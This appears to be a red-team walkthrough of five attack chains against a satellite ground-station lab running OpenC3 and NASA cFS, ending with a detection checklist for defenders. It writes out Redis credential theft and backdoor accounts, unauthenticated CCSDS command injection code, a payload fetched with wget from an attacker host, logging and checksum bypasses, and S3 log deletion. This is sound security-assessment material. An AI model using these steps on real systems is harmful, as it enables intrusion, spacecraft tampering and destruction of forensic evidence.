# 攻擊鏈逐步操作分析 — 攻擊者視角
## Attack Chain Step-by-Step Walkthrough — Adversary Perspective

**版本**: 1.0 | **日期**: 2026-05-15 | **配套**: `ATTACK_CHAIN_TACTICAL_ANALYSIS.md`

---

## 攻擊鏈總覽

```mermaid
graph TD
    subgraph "Chain 1: Ground→Space APT"
        C1A[POC-05 憑證收割] --> C1B[POC-02 ACL 後門] --> C1C[POC-03 cFS 注入]
    end
    subgraph "Chain 2: 隱形修改"
        C2A[POC-25 EVS 靜默] --> C2B[POC-29 CS 繞過] --> C2C[POC-26 MM 讀寫] --> C2D[POC-27 CDS 植入]
    end
    subgraph "Chain 3: CFDP 全頻譜"
        C3A[POC-12 嗅探] --> C3B[POC-03 注入] --> C3C[POC-28 ES RCE] --> C3D[POC-30 CFDP 後門]
    end
    subgraph "Chain 4: 地面站接管"
        C4A[POC-17 列舉] --> C4B[POC-10 金鑰偽造] --> C4C[POC-06 路由劫持] --> C4D[POC-08 惡意Plugin] --> C4E[POC-24 後門啟動]
    end
    subgraph "Chain 5: 遙測操縱"
        C5A[POC-05 憑證] --> C5B[POC-01 反鑑識] --> C5C[POC-04 偽造遙測] --> C5D[POC-19 劫持TO_LAB] --> C5E[POC-11 銷毀證據]
    end
```

---

## Chain 1: Ground-to-Space APT Kill Chain

**攻擊者目標**: 從地面站滲透，最終控制衛星飛行軟體
**路徑**: Ground Segment → Link Segment → Space Segment
**所需前提**: 攻擊者可存取 OpenC3 所在的 Docker 網路

### Step 1 — 偵察與憑證收割 (POC-05)

**攻擊者做了什麼：**

攻擊者首先掃描 Docker compose 環境，發現 `.env` 檔案中包含所有服務的明文密碼：

```bash
# 攻擊者讀取 .env 檔案
cat .env
# 取得: OPENC3_REDIS_PASSWORD=openc3password
# 取得: OPENC3_BUCKET_PASSWORD=openc3bucketpassword
# 取得: OPENC3_SERVICE_PASSWORD=openc3service
```

接著用取得的 Redis 密碼連線，執行偵察三連：

```bash
redis-cli -h 172.18.0.3 -a openc3password

# 偵察三連 — 5 秒內完成
ACL LIST          # → 列出所有帳號權限
CONFIG GET *      # → 取得完整 Redis 設定
KEYS *            # → 列出所有 key（含 OPENC3__TOKEN）
```

**攻擊者取得了什麼：**
- ✅ Redis 管理員密碼
- ✅ 所有 Redis ACL 帳號清單
- ✅ `OPENC3__TOKEN` API 認證 token
- ✅ 完整的 Redis 設定資訊

**段落**: Ground Segment
**SPARTA**: REC-0003 (Gather Ground Segment Info)
**ATT&CK**: T1552 (Unsecured Credentials)

---

### Step 2 — 建立持久後門帳號 (POC-02)

**攻擊者做了什麼：**

利用 Step 1 取得的管理員權限，在 Redis 中建立一個偽裝成合法服務的後門帳號：

```bash
# 建立後門帳號 — 偽裝為監控服務
ACL SETUSER svc_monitor on >backdoor_pwd ~* +@all
# ~*     = 可存取所有 key
# +@all  = 可執行所有指令
# 帳號名稱偽裝為合法的監控服務

# 持久化 — 寫入磁碟，重啟後仍存在
ACL SAVE
```

**為什麼這一步很關鍵：**
- 即使管理員更改原始密碼，攻擊者仍可用 `svc_monitor` 帳號重新進入
- 帳號名稱 `svc_monitor` 看起來像合法服務帳號，不易被發現
- `ACL SAVE` 確保容器重啟後後門仍存在

**段落**: Ground Segment
**SPARTA**: IA-0007.02 (Compromise Ground System), PER-0005 (Credentialed Persistence)
**ATT&CK**: T1136 (Create Account), T1098 (Account Manipulation)

---

### Step 3 — 跨段攻擊：注入 cFS 指令 (POC-03)

**攻擊者做了什麼：**

攻擊者已完全控制地面站 Redis，現在利用 CI_LAB 的 **無認證 UDP 接口** 向衛星飛行軟體注入指令：

```python
# 構造 CCSDS 指令封包
ccsds_header = struct.pack('>HHH',
    0x1800 | 0x25,  # StreamID = CFE_ES_CMD_MID (0x1825)
    0xC000,          # Sequence: unsegmented
    1 + 0            # Length: secondary header + 0 payload
)
sec_header = struct.pack('BB', 0x00, 0x00)  # CC=0 → NOOP

# 透過 UDP 發送至 CI_LAB — 完全無認證
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.sendto(ccsds_header + sec_header, ('127.0.0.1', 1234))
```

攻擊者可以發送的危險指令：

```
CFE_ES_NOOP        → 驗證指令通道可用
CFE_TIME_SET_MET   → 篡改任務經過時間（影響所有時間依賴操作）
TO_LAB_OUTPUT       → 將遙測重定向至攻擊者 IP
```

**為什麼可以成功：**
- CI_LAB UDP 1234 **完全無認證** — 任何人都可以發送 CCSDS 封包
- 無來源 IP 白名單
- 無 HMAC / 數位簽章驗證
- 封包格式公開（NASA cFS 開源）

**段落**: Link → Space Segment
**SPARTA**: EX-0001.01 (Code Execution via Spoofed Command), IMP-0002 (Inject Commands)
**ATT&CK**: T1059 (Command & Scripting Interpreter)

### Chain 1 偵測窗口

```
┌─ t=0s ────── Step 1: Redis 偵察三連 ──────┐
│  ACL LIST + CONFIG GET + KEYS *            │
├─ t=30s ───── Step 2: ACL 後門建立 ─────────┤
│  ACL SETUSER + ACL SAVE                    │
├─ t=120s ──── Step 3: CCSDS 指令注入 ───────┤
│  UDP 1234 非白名單來源                      │
└─ t=300s ──── 5 分鐘完成全鏈 ───────────────┘

偵測規則: 三步驟在 5 分鐘內完成 → 確認 APT 攻擊鏈
```

---

## Chain 2: Stealth Modification Chain (最危險)

**攻擊者目標**: 無痕修改飛行軟體，植入跨重啟存活的持久後門
**路徑**: Space Segment 內部橫向
**所需前提**: 攻擊者已可注入 CCSDS 指令（Chain 1 Step 3 完成）

### Step 1 — 關閉所有監控 (POC-25)

**攻擊者的思路：** 「在動手之前，先讓所有監視攝影機失效。」

攻擊者透過三層操作，完全癱瘓 cFE 事件服務（EVS）：

```
指令 1: DISABLE_APP_EVENT_TYPE
  → 關閉「所有 App」的「所有事件等級」
  → EVS 不再報告任何 App 的 DEBUG/INFO/ERROR/CRITICAL 事件

指令 2: ADD_EVENT_FILTER mask=0xFFFF
  → 針對特定高風險 EID 加裝過濾器
  → mask=0xFFFF 表示「每一個事件都被過濾掉」
  → 即使 DISABLE 被還原，這些 EID 仍不會觸發

指令 3: SET_LOG_MODE = DISCARD
  → EVS 日誌寫滿後直接丟棄新事件（不覆蓋舊的）
  → 防止日誌中出現攻擊痕跡

指令 4: CLEAR_LOG
  → 清除目前所有 EVS 日誌
  → 消滅已記錄的攻擊痕跡
```

**效果**: 從這一刻起，cFS 系統「眼盲耳聾」— 後續所有操作都不會被記錄。

**SPARTA**: DE-0009, DE-0010 | **ATT&CK**: T1562.001, T1070

---

### Step 2 — 繞過完整性檢查 (POC-29)

**攻擊者的思路：** 「監控關了，但還有 Checksum 驗證會發現我改了東西。」

cFS CS (Checksum) App 會定期掃描記憶體，比對 baseline hash。攻擊者用五步鏈繞過：

```
Step 2a: CS_DISABLE_ALL_CS    → 關閉所有 CS 檢查
         ↓ CS 完全停止掃描

Step 2b: (此時可自由修改任何記憶體/檔案)
         ↓ 沒有任何機制會發現修改

Step 2c: CS_RECOMPUTE_BASELINE → 用「被修改後的內容」重新計算 hash
         ↓ baseline 被汙染為攻擊者的版本

Step 2d: CS_ENABLE_ALL_CS     → 重新啟動 CS 檢查
         ↓ CS 恢復運行，但 baseline 已經是惡意的

Step 2e: 結果：CS 永遠不會報警
         因為「現在的狀態」=「baseline」= 攻擊者修改後的版本
```

**SPARTA**: DE-0005 | **ATT&CK**: T1562.001, T1036

---

### Step 3 — 任意記憶體讀寫 (POC-26)

**攻擊者的思路：** 「監控瞎了、CS 也不會報警。現在我可以讀寫任何位址。」

利用 cFS MM (Memory Manager) App 的合法指令：

```
讀取（偵察）:
  MM_PEEK_CC=2
  → 指定任意 RAM 位址 → 讀取 1-4 bytes
  → 用途：找到關鍵資料結構的位址（函數指標、設定值）

  MM_DUMP_IN_EVENT_CC=7
  → 將記憶體內容嵌入 EVS 事件訊息中
  → Covert Channel: 即使遙測被監控，資料藏在事件裡

  LOOKUP_SYM_CC=9
  → 查詢符號表：函數名稱 → 記憶體位址
  → 找到 cFE 核心函數指標位址

寫入（植入）:
  MM_POKE_CC=3
  → 指定任意 RAM 位址 → 寫入 1-4 bytes
  → 用途：修改函數指標 → 劫持執行流程
  → 用途：修改設定值 → 改變系統行為
  → 用途：注入 shellcode 到可執行記憶體區段
```

**SPARTA**: EX-0001.01, EXF-0008 | **ATT&CK**: T1059, T1565.001

---

### Step 4 — 跨重啟持久植入 (POC-27)

**攻擊者的思路：** 「記憶體修改在重啟後會消失。我需要一個重啟後仍活著的方式。」

利用 cFE CDS (Critical Data Store) — 設計用於跨 Processor Reset 保存關鍵資料：

```
Step 4a: CDS_REGISTER
  → 在 CDS 中註冊一個新的資料區塊
  → 名稱偽裝為合法（如 "SCH_LAB.RuntimeData"）

Step 4b: CDS_WRITE
  → 將惡意 payload/觸發 flag 寫入 CDS 區塊
  → CDS 資料存在 /cf/cfe_cds.dat 備份檔中

Step 4c: 搭配 POC-28 (ES_START_APP)
  → 惡意 App 在啟動時讀取 CDS flag
  → if (CDS flag == ACTIVE) → 執行 payload
  → Processor Reset 後 CDS 保留 → App 重啟 → 自動執行

持久化時間線:
  t=0    攻擊者植入 CDS + 啟動惡意 App
  t=∞    每次重啟 → CDS 保留 → App 讀取 flag → 自動觸發
         直到有人手動清除 CDS 或重刷整個飛行軟體
```

**SPARTA**: PER-0001, EX-0003 | **ATT&CK**: T1542.003, T1565

### Chain 2 為什麼最危險

```
1. 監控已關閉（EVS Silent）    → 沒有人會「看到」攻擊
2. CS 被重算 baseline          → 沒有人會「驗出」修改
3. 記憶體任意讀寫              → 可以修改「任何東西」
4. CDS 跨重啟存活              → 重啟也「殺不死」植入物

結論：攻擊者擁有 God Mode，且完全隱形。
唯一偵測方式：離線比對飛行軟體 image hash。
```

---

## Chain 3: CFDP Full-Spectrum Backdoor

**攻擊者目標**: 建立隱蔽的雙向 C2 通道，可上傳武器/下載機密
**路徑**: Ground → Link → Space → Exfiltration
**所需前提**: 可存取 Docker 網路 + CI_LAB UDP 可達

### Step 1 — 被動嗅探取得憑證 (POC-12)

```
攻擊者在 Docker bridge 網路上架設嗅探器：

tcpdump -i br-xxxxx -A 'tcp port 6379 or tcp port 2900'

擷取到的明文資料:
  ① Redis AUTH openc3password         ← Redis 密碼
  ② Authorization: Bearer eyJhbG...   ← API token
  ③ CCSDS telemetry frames            ← 遙測資料結構

無 TLS 的後果: 所有通訊明文傳輸，被動嗅探即可取得完整認證資訊。
```

### Step 2 — 建立指令注入通道 (POC-03)

```
用 Step 1 學到的 CCSDS 封包格式，向 CI_LAB 注入指令:

sock.sendto(ccsds_noop_packet, ('cfs-host', 1234))
→ 確認指令通道可用（EVS 回報 NOOP received）

此時攻擊者已可發送任意 cFS 指令。
```

### Step 3 — 載入任意程式碼 (POC-28)

```
利用 cFE ES (Executive Services) 的合法 App 管理功能：

方法 A — ES_START_APP (最常見):
  1. 先透過 CFDP 上傳 backdoor.so 到 /cf/ (見 Step 4)
  2. 發送 ES_START_APP 指令:
     App Name:    "HEALTH_MON"     (偽裝為健康監控)
     Entry Point: "BD_Main"
     File Path:   "/cf/backdoor.so"
     Stack Size:  16384
     Priority:    100
  3. cFE 載入 .so → 執行 BD_Main() → 攻擊者程式碼在 cFS context 中運行

方法 B — ES_RELOAD_APP (替換合法 App):
  1. 上傳 evil_tolab.so 到 /cf/
  2. ES_RELOAD_APP "TO_LAB" "/cf/evil_tolab.so"
  3. TO_LAB 被替換 → 攻擊者控制所有遙測輸出

方法 C — ES_SHELL_CMD (直接 Shell, 部分 mission 已停用):
  1. ES_SHELL_CMD "wget http://attacker/payload -O /cf/bd.so"
  2. 直接在 OS 層執行任意指令
```

### Step 4 — CFDP 雙向後門 (POC-30)

```
利用 CF App 的檔案傳輸功能建立完整 C2:

上行（上傳武器）:
  攻擊者 → [Metadata PDU] → [FileData PDU ×N] → [EOF PDU]
  → CF App 自動存入: /cf/backdoor.so
  → 流量看起來像正常 CFDP 檔案傳輸

下行（竊取資料）:
  發送 CF_TX_FILE 指令:
    src: "/cf/cfe_evs.log"    → 事件日誌
    src: "/ram/*"              → RAM 資料
    src: "/cf/es_app_query.dat" → App 清單
  → CF App 透過 CFDP 發送到攻擊者指定的 entity ID

完整 RCE 流程（3 步）:
  1. CFDP upload backdoor.so → /cf/
  2. ES_START_APP /cf/backdoor.so
  3. ES_STOP_APP + FM_DELETE /cf/backdoor.so → 清除痕跡

隱蔽性: 流量完全偽裝為正常 CFDP Class 1 檔案傳輸。
```

---

## Chain 4: Ground Infrastructure Takeover

**攻擊者目標**: 完全控制 OpenC3 COSMOS 地面站
**路徑**: Ground Segment 內部
**所需前提**: 可存取 OpenC3 Web UI (port 2900)

### Step 1 — 攻擊面列舉 (POC-17)

```
GET /openc3-api/plugins
→ 發現 openc3-cosmos-demo 插件仍安裝
→ 取得完整的 target/interface/command 清單
→ 已知：INST 目標、所有指令 ID、封包格式
→ 不需逆向工程，所有攻擊面直接暴露
```

### Step 2 — 偽造管理員身份 (POC-10)

```
從 .env 取得 SECRET_KEY_BASE
→ 用此金鑰偽造 Rails session cookie → 取得管理員 session
→ 用此金鑰偽造 API Bearer token → 取得 API 完整權限
→ 攻擊者現在擁有管理員等級的 API 存取
```

### Step 3 — 劫持流量路由 (POC-06)

```
Traefik API 無需額外認證:
  GET  /api/http/routers  → 列舉所有路由規則
  PUT  /api/providers/file → 注入新路由規則
→ 攻擊者可將任意 URL 路由到攻擊者控制的後端
→ 可攔截所有 API 請求（中間人攻擊）
```

### Step 4 — 安裝惡意插件 (POC-08)

```
用 Step 2 的管理員 token:
  POST /openc3-api/plugins/install
  Body: 惡意 .gem 檔案（內含 backdoor MICROSERVICE）

.gem 包含:
  plugin.txt → MICROSERVICE BACKDOOR_SVC
  backdoor.rb → 在 operator 容器中執行任意 Ruby

安裝後:
  → openc3-operator 自動 spawn 新 microservice
  → 攻擊者程式碼以 operator 權限執行
  → 可存取 Redis、可存取所有 volume
```

### Step 5 — 啟動持久後門 (POC-24)

```
透過 Step 4 安裝的 route-backdoor plugin:
  → TCP 2950 開啟 → Redis TCP proxy
  → Traefik 路由 /system-status → port 2950
  → 外部攻擊者可直接連接 Redis（繞過所有 ACL）

持久性:
  → Plugin 以 Docker restart: unless-stopped 運行
  → 即使容器重啟，後門自動恢復
  → 從外部看只是一個 /system-status 頁面
```

---

## Chain 5: Telemetry Manipulation Chain

**攻擊者目標**: 偽造遙測資料讓操作員做出錯誤決策，同時銷毀證據
**路徑**: Ground + Link Segment

### Step 1-2 — 憑證收割 + 反鑑識 (POC-05 → POC-01)

```
POC-05: 取得 Redis 密碼 + API token（同 Chain 1 Step 1）
POC-01: 立即執行反鑑識操作:
  CONFIG SET loglevel debug      → 淹沒日誌（雜訊掩護）
  CONFIG SET save ''             → 停用 RDB 持久化
  CONFIG SET slowlog-max-len 0   → 清除慢查詢記錄
  CONFIG REWRITE                 → 持久化設定變更
```

### Step 3 — 地面端遙測偽造 (POC-04)

```
攻擊者直接向 Redis Stream 注入偽造遙測:

redis-cli XADD DEFAULT__DECOM__CFS__HEALTH_TLM '*' \
  cpu_utilization "12" \
  memory_free "85000" \
  cmd_valid_count "1234" \
  timestamp "$(date +%s)"

→ OpenC3 Dashboard 顯示偽造的正常數值
→ 操作員看到「一切正常」
→ 實際上衛星可能已經出現異常
```

### Step 4 — 鏈路層遙測劫持 (POC-19)

```
透過 CI_LAB 向 TO_LAB 發送 ENABLE_OUTPUT 指令:

payload = attacker_ip.encode().ljust(16, b'\x00')
→ TO_LAB 將所有遙測重導向到攻擊者 IP
→ 合法地面站不再收到任何遙測
→ 攻擊者可讀取所有真實遙測（情報收集）
→ 搭配 Step 3: 地面站看到偽造資料，攻擊者看到真實資料
```

### Step 5 — 銷毀證據 (POC-11)

```
用收割到的 S3 憑證:
  aws s3 rm s3://logs/ --recursive    → 刪除所有日誌
  aws s3 cp evil.html s3://tools/     → 替換 Web UI（植入 XSS）

無 Object Lock / WORM:
  → 日誌可被永久刪除
  → 無版本控制 → 無法還原
  → 鑑識團隊失去所有歷史記錄
```

---

## 攻擊鏈交互關係

```
Chain 1 (Ground→Space APT)
  └──→ 提供 Chain 2 的前提條件（CCSDS 指令通道）
       └──→ Chain 2 (Stealth Mod) 提供無痕環境
            └──→ Chain 3 (CFDP) 可在無痕環境下建立 C2

Chain 4 (Ground Takeover)
  └──→ 地面站完全控制後，可同時執行 Chain 1+5
       └──→ Chain 5 (Telemetry) 掩護 Chain 1 的活動

完整 APT 劇本: Chain 4 → Chain 1 → Chain 2 → Chain 3 → Chain 5
               地面站接管 → 建立指令通道 → 關閉監控 → C2 後門 → 偽造遙測掩護
```

---

## 防禦者偵測檢查清單

| 偵測點 | 監控指令 | 觸發條件 |
|--------|---------|---------|
| Redis 偵察 | `MONITOR \| grep 'ACL LIST\|CONFIG GET\|KEYS'` | 三連在 30 秒內 |
| ACL 後門 | `ACL LIST \| diff baseline -` | 出現非預期帳號 |
| CCSDS 注入 | `tcpdump 'udp port 1234'` | 非白名單 src IP |
| EVS 靜默 | `grep 'DISABLE_APP_EVENT_TYPE' cfs.log` | 任何出現 |
| CS 繞過 | `grep 'CS_DISABLE.*CS_RECOMPUTE' cfs.log` | DISABLE→RECOMPUTE 序列 |
| MM 寫入 | `grep 'MM_POKE' cfs.log` | 任何 POKE 操作 |
| ES 載入 | `grep 'START_APP' cfs.log` | 非預期 App 名稱 |
| CFDP 異常 | `grep 'CF_TX_FILE\|CF_RX' cfs.log` | 非計畫傳輸 |
| S3 刪除 | `docker logs openc3-minio \| grep DELETE` | logs bucket 刪除 |
| Plugin 安裝 | `ls plugins/DEFAULT/*.gem` | 新增非預期 .gem |

---

*本文件與 [ATTACK_CHAIN_TACTICAL_ANALYSIS.md](./ATTACK_CHAIN_TACTICAL_ANALYSIS.md) 及 [POC_HANDBOOK.md](./POC_HANDBOOK.md) 配套使用。*
